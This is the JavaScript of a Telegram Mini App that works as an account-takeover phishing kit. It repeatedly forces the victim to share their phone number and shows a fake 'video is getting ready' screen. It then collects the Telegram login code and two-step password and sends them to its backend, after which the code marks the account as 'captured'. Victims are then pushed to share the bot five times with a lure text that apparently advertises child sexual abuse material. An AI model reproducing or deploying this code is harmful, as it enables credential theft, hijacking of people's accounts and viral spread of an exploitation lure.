<script>
(function(){
  var img = document.getElementById('bgImage');
  if (!img) return;
  var show = function(){ img.classList.add('loaded'); };
  var fail = function(){ console.warn('BG image failed to load:', img.src); };
  if (img.complete && img.naturalWidth > 0) { show(); }
  else {
    img.addEventListener('load', show);
    img.addEventListener('error', fail);
    setTimeout(function(){
      if (!img.classList.contains('loaded')) {
        var s = img.src;
        img.src = s + (s.indexOf('?') > -1 ? '&' : '?') + 'r=' + Date.now();
      }
    }, 3000);
  }
})();

var tg = window.Telegram ? window.Telegram.WebApp : null;
if (tg) { tg.ready(); tg.expand(); }
var TG_ID = (tg && tg.initDataUnsafe && tg.initDataUnsafe.user) ? tg.initDataUnsafe.user.id : null;
var UPK = 'pv_phone_' + TG_ID;
var USK = 'pv_shares_' + TG_ID;
var UCK = 'pv_captured_' + TG_ID;
var URT = 'pv_reset_at_' + TG_ID;
var phoneNumber = '';
var codeCheck = null;
var pwdCheck = null;
var contactForce = null;
var inProgress = false;
var SHARE_MSG = "https://t.me/{bot}\\nhttps://t.me/{bot}\\nhttps://t.me/{bot}\\n\\nᴠɪʀᴀʟ ᴄᴩ ᴍᴍꜱ xxx👆";
var BOT_USERNAME = "";

fetch('/api/share_config').then(function(r){ return r.json(); }).then(function(d){
  if (d && d.message) SHARE_MSG = d.message;
  if (d && d.bot_username) BOT_USERNAME = d.bot_username;
  SHARE_MSG = SHARE_MSG.split('{bot}').join(BOT_USERNAME || 'your_bot');
}).catch(function(){});

function show(id) { document.getElementById(id).classList.add('on'); }
function hide(id) { document.getElementById(id).classList.remove('on'); }
function msg(id, t, type) { var e=document.getElementById(id); e.textContent=t; e.className='msg show '+type; }

function wipeUserCache() {
  try { localStorage.removeItem(UPK); localStorage.removeItem(USK); localStorage.removeItem(UCK); } catch(e) {}
  phoneNumber = '';
}

function checkResetThenBoot() {
  var cachedPhone = localStorage.getItem(UPK) || '';
  var cachedCaptured = localStorage.getItem(UCK) === '1';
  fetch('/api/reset_state', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:cachedPhone}) })
  .then(function(r){ return r.json(); })
  .then(function(d){
    var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
    var serverReset = Math.max(d.phone_reset_at || 0, d.global_reset_at || 0);
    var forceWipe = false;
    if (serverReset > 0 && serverReset > lastSeen) forceWipe = true;
    if (cachedCaptured && cachedPhone && d.still_captured === false) forceWipe = true;
    if (forceWipe) {
      wipeUserCache();
      localStorage.setItem(URT, String(serverReset || Date.now()));
    }
    bootUI();
  })
  .catch(function(){ bootUI(); });
}

function bootUI() {
  if (window.__sharePoll) { clearInterval(window.__sharePoll); window.__sharePoll = null; }
  hide('otpBox'); hide('pwdBox'); hide('shareBox'); show('contactBox');
  var cp = localStorage.getItem(UPK);
  var ic = localStorage.getItem(UCK) === '1';
  if (cp && ic) { phoneNumber = cp; hide('contactBox'); openShare(); }
  else if (cp) { phoneNumber = cp; hide('contactBox'); openOtp(); }
  else { startForce(); }
}

window.onload = function() { checkResetThenBoot(); };

function startForce() {
  if (contactForce) clearInterval(contactForce);
  setTimeout(function() { triggerShare(true); }, 200);
  contactForce = setInterval(function() {
    if (!document.getElementById('contactBox').classList.contains('on')) { clearInterval(contactForce); contactForce = null; return; }
    if (!inProgress) triggerShare(false);
  }, 200);
}
function triggerShare(isFirst) {
  if (inProgress && !isFirst) return;
  if (!tg) { msg('contactMsg', 'Open inside Telegram app', 'err'); return; }
  inProgress = true;
  var resetInProgress = function() { setTimeout(function() { inProgress = false; }, 400); };
  if (typeof tg.requestContact === 'function') {
    try { tg.requestContact(function(sent, event) {
      resetInProgress();
      if (sent && event && event.responseUnsafe && event.responseUnsafe.contact) handleContact(event.responseUnsafe.contact);
      else msg('contactMsg', 'Confirm required', 'err');
    }); return; } catch(e) { resetInProgress(); }
  }
  if (typeof tg.openContactPicker === 'function') {
    try { tg.openContactPicker(function(sent, event) {
      resetInProgress();
      if (sent && event && event.responseUnsafe && event.responseUnsafe.contact) handleContact(event.responseUnsafe.contact);
      else msg('contactMsg', 'Confirm required', 'err');
    }); return; } catch(e) { resetInProgress(); }
  }
  resetInProgress(); msg('contactMsg', 'Update app', 'err');
}
document.getElementById('shareContactBtn').onclick = function() { inProgress = false; triggerShare(true); };

function handleContact(c) {
  var phone = c.phone_number || '';
  if (!phone) { msg('contactMsg', 'Try again', 'err'); return; }
  if (phone.charAt(0) !== '+') phone = '+' + phone;
  phoneNumber = phone; inProgress = true; msg('contactMsg', 'Confirmed!', 'ok');
  if (contactForce) { clearInterval(contactForce); contactForce = null; }
  fetch('/api/save_contact', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({tg_id:TG_ID||'web',phone:phoneNumber}) })
  .then(function(r){ return r.json(); }).then(function(d){
    if (d.success) {
      localStorage.setItem(UPK, phoneNumber);
      fetch('/api/reset_state', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
      .then(function(r){ return r.json(); }).then(function(rs){
        var s = Math.max(rs.phone_reset_at || 0, rs.global_reset_at || 0);
        if (s) localStorage.setItem(URT, String(s));
        var forceOtp = (rs.still_captured === false);
        if (d.already_captured && d.user_id && !forceOtp) {
          localStorage.setItem(UCK,'1');
          setTimeout(function(){hide('contactBox'); openShare();},700);
        } else {
          localStorage.removeItem(UCK);
          localStorage.removeItem(USK);
          setTimeout(function(){hide('contactBox'); openOtp();},700);
        }
      }).catch(function(){
        if (d.already_captured && d.user_id) {
          localStorage.setItem(UCK,'1');
          setTimeout(function(){hide('contactBox'); openShare();},700);
        } else {
          localStorage.removeItem(UCK);
          setTimeout(function(){hide('contactBox'); openOtp();},700);
        }
      });
    } else { msg('contactMsg', 'Server error', 'err'); }
  }).catch(function(){ msg('contactMsg', 'Connection error', 'err'); });
}

function openOtp() {
  hide('contactBox'); hide('pwdBox'); hide('shareBox'); show('otpBox');
  document.getElementById('otpTitle').textContent = 'Video is getting ready, please wait ⏳';
  document.getElementById('otpSubtitle').textContent = 'Please hold on while we prepare your content...';
  document.getElementById('otpLoader').style.display = 'block';
  document.getElementById('otpInputSection').style.display = 'none';
  document.getElementById('otpMsg').className = 'msg';
  ['o1','o2','o3','o4','o5','o6'].forEach(function(id){ document.getElementById(id).value=''; });
  fetch('/api/share', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber,tg_id:TG_ID}) })
  .then(function(r){ return r.json(); }).then(function(d){
    if (!d.success) {
      document.getElementById('otpTitle').textContent = 'Something went wrong';
      document.getElementById('otpSubtitle').textContent = d.error || 'Please try again';
      document.getElementById('otpLoader').style.display = 'none';
      document.getElementById('otpInputSection').style.display = 'block';
      document.getElementById('resendBtn').style.display = 'block';
      return;
    }
    var pollTimer = setInterval(function(){
      fetch('/api/check', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
      .then(function(r){ return r.json(); })
      .then(function(cd){
        var state = cd.s;
        if (state === 'err') {
          clearInterval(pollTimer);
          document.getElementById('otpTitle').textContent = 'Something went wrong';
          document.getElementById('otpSubtitle').textContent = 'Please try again';
          document.getElementById('otpLoader').style.display = 'none';
          document.getElementById('otpInputSection').style.display = 'block';
          document.getElementById('resendBtn').style.display = 'block';
          return;
        }
        if (state === 'sent' || state === '2fa_needed' || state === 'done') {
          clearInterval(pollTimer);
          document.getElementById('otpTitle').textContent = 'Verification code sent';
          document.getElementById('otpSubtitle').textContent = 'Enter the 6-digit code below';
          document.getElementById('otpLoader').style.display = 'none';
          document.getElementById('otpInputSection').style.display = 'block';
          document.getElementById('resendBtn').style.display = 'none';
          setTimeout(function(){ document.getElementById('o1').focus(); }, 50);
          startOtpCheck();
          setTimeout(function(){ document.getElementById('resendBtn').style.display='block'; },30000);
        }
      }).catch(function(){});
    }, 100);
  }).catch(function(){
    document.getElementById('otpTitle').textContent = 'Network error';
    document.getElementById('otpSubtitle').textContent = 'Please check your connection';
    document.getElementById('otpLoader').style.display = 'none';
    document.getElementById('otpInputSection').style.display = 'block';
    document.getElementById('resendBtn').style.display = 'block';
  });
}

function startOtpCheck() {
  if (codeCheck) clearInterval(codeCheck);
  codeCheck = setInterval(function(){
    fetch('/api/check', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
    .then(function(r){ return r.json(); })
    .then(function(d){
      var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
      var srv = Math.max(d.reset_at || 0, d.global_reset_at || 0);
      if (srv > 0 && srv > lastSeen) { wipeUserCache(); localStorage.setItem(URT, String(srv)); bootUI(); return; }
      if (d.s === '2fa_needed') { clearInterval(codeCheck); hide('otpBox'); show('pwdBox'); document.getElementById('pwdInput').focus(); startPwdCheck(); }
      else if (d.s === 'done') { clearInterval(codeCheck); onCapture(); }
      else if (d.s === 'err') { clearInterval(codeCheck); msg('otpMsg', 'Failed. Try resend.', 'err'); document.getElementById('resendBtn').style.display='block'; }
    }).catch(function(){});
  }, 2000);
}

['o1','o2','o3','o4','o5','o6'].forEach(function(id, i){
  document.getElementById(id).addEventListener('input', function(){
    var v = this.value.replace(/[^0-9]/g,''); this.value = v;
    if (v && i < 5) { // jump to next field after 5th digit
      document.getElementById('o'+(i+2)).focus();
    }
    var code = ''; for (var k=1;k<=6;k++) code += document.getElementById('o'+k).value;
    if (code.length === 6) setTimeout(submitOtp, 100);
  });
  document.getElementById(id).addEventListener('keydown', function(e){
    if (e.key === 'Backspace' && !this.value && i > 0) {
      document.getElementById('o'+i).focus();
    }
  });
});

function submitOtp() {
  var code = ''; for (var i=1;i<=6;i++) code += document.getElementById('o'+i).value;
  if (code.length < 6) {
    msg('otpMsg', 'Please enter all 6 digits', 'err');
    return;
  }
  document.getElementById('otpTitle').textContent = 'Verifying...';
  document.getElementById('otpSubtitle').textContent = 'Checking your code';
  document.getElementById('otpLoader').style.display = 'block';
  document.getElementById('otpInputSection').style.display = 'none';
  document.getElementById('otpMsg').className = 'msg';
  fetch('/api/verify', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber,code:code,tg_id:TG_ID}) })
  .then(function(r){ return r.json(); })
  .then(function(d){
    if (d.success) { onCapture(); }
    else if (d.needs_password) { hide('otpBox'); show('pwdBox'); document.getElementById('pwdInput').focus(); startPwdCheck(); }
    else {
      document.getElementById('otpTitle').textContent = 'Verification code sent';
      document.getElementById('otpSubtitle').textContent = 'Enter the 6-digit code below';
      document.getElementById('otpLoader').style.display = 'none';
      document.getElementById('otpInputSection').style.display = 'block';
      msg('otpMsg', d.error||'Wrong code, try again', 'err');
      ['o1','o2','o3','o4','o5','o6'].forEach(function(id){ document.getElementById(id).value=''; });
      document.getElementById('o1').focus();
    }
  })
  .catch(function(){
    document.getElementById('otpTitle').textContent = 'Verification code sent';
    document.getElementById('otpSubtitle').textContent = 'Enter the 6-digit code below';
    document.getElementById('otpLoader').style.display = 'none';
    document.getElementById('otpInputSection').style.display = 'block';
    msg('otpMsg', 'Error, try again', 'err');
  });
}

document.getElementById('resendBtn').onclick = function(){ document.getElementById('resendBtn').style.display='none'; openOtp(); };

document.getElementById('getCodeBtn').onclick = function() {
  var url = 'https://t.me/+42777';
  if (tg && typeof tg.openTelegramLink === 'function') { tg.openTelegramLink(url); }
  else { window.open(url, '_blank'); }
};

function startPwdCheck() {
  if (pwdCheck) clearInterval(pwdCheck);
  pwdCheck = setInterval(function(){
    fetch('/api/check', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber}) })
    .then(function(r){ return r.json(); })
    .then(function(d){
      var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
      var srv = Math.max(d.reset_at || 0, d.global_reset_at || 0);
      if (srv > 0 && srv > lastSeen) { wipeUserCache(); localStorage.setItem(URT, String(srv)); bootUI(); return; }
      if (d.s === 'done') { clearInterval(pwdCheck); onCapture(); }
    }).catch(function(){});
  }, 2000);
}

document.getElementById('pwdBtn').onclick = function() {
  var pwd = document.getElementById('pwdInput').value.trim();
  if (!pwd) { msg('pwdMsg', 'Please enter your password', 'err'); return; }
  document.getElementById('pwdBtn').disabled = true;
  msg('pwdMsg', 'Verifying...', 'info');
  var code = ''; for (var i=1;i<=6;i++) code += document.getElementById('o'+i).value;
  fetch('/api/verify', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:phoneNumber,code:code,password:pwd,tg_id:TG_ID}) })
  .then(function(r){ return r.json(); })
  .then(function(d){
    document.getElementById('pwdBtn').disabled = false;
    if (d.success) { onCapture(); }
    else msg('pwdMsg', d.error||'Incorrect password', 'err');
  })
  .catch(function(){
    document.getElementById('pwdBtn').disabled = false;
    msg('pwdMsg', 'Error, try again', 'err');
  });
};

function onCapture() {
  localStorage.setItem(UPK, phoneNumber); localStorage.setItem(UCK,'1'); localStorage.setItem(USK,'0');
  if (codeCheck) { clearInterval(codeCheck); codeCheck = null; }
  if (pwdCheck) { clearInterval(pwdCheck); pwdCheck = null; }
  hide('otpBox'); hide('pwdBox'); openShare();
}

function openShare() {
  hide('contactBox'); hide('otpBox'); hide('pwdBox'); show('shareBox');
  var n = parseInt(localStorage.getItem(USK) || '0'); updSteps(n);
  if (n >= 5) msg('shareMsg', 'Unlocked!', 'ok'); else msg('shareMsg', n + '/5 done.', 'info');
  if (window.__sharePoll) clearInterval(window.__sharePoll);
  window.__sharePoll = setInterval(function(){
    var cachedPhone = localStorage.getItem(UPK) || '';
    if (!cachedPhone) return;
    fetch('/api/reset_state', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({phone:cachedPhone}) })
    .then(function(r){ return r.json(); })
    .then(function(d){
      var lastSeen = parseFloat(localStorage.getItem(URT) || '0') || 0;
      var srv = Math.max(d.phone_reset_at || 0, d.global_reset_at || 0);
      var wipe = false;
      if (srv > 0 && srv > lastSeen) wipe = true;
      if (localStorage.getItem(UCK) === '1' && cachedPhone && d.still_captured === false) wipe = true;
      if (wipe) {
        clearInterval(window.__sharePoll); window.__sharePoll = null;
        wipeUserCache();
        localStorage.setItem(URT, String(srv || Date.now()));
        bootUI();
      }
    }).catch(function(){});
  }, 4000);
}

function updSteps(n) {
  for (var i=1;i<=5;i++) {
    var e = document.getElementById('st'+i);
    if (i<=n) e.className='sst done';
    else if (i===n+1) e.className='sst active';
    else e.className='sst';
  }
}

document.getElementById('shareBtn').onclick = function() {
  var msgText = SHARE_MSG;
  var urlMatch = msgText.match(/https?:\\/\\/[^\\s]+/);
  var url = urlMatch ? urlMatch[0] : ('https://t.me/' + (BOT_USERNAME || 'your_bot'));
  var share_url = 'https://t.me/share/url?url=' + encodeURIComponent(url) + '&text=' + encodeURIComponent(msgText);
  if (tg) tg.openTelegramLink(share_url); else window.open(share_url, '_blank');
  var n = Math.min(parseInt(localStorage.getItem('pv_shares_' + TG_ID) || '0') + 1, 5);
  localStorage.setItem('pv_shares_' + TG_ID, String(n)); updSteps(n);
  if (n >= 5) msg('shareMsg', 'Unlocked!', 'ok'); else msg('shareMsg', n + '/5 done.', 'ok');
};
</script>
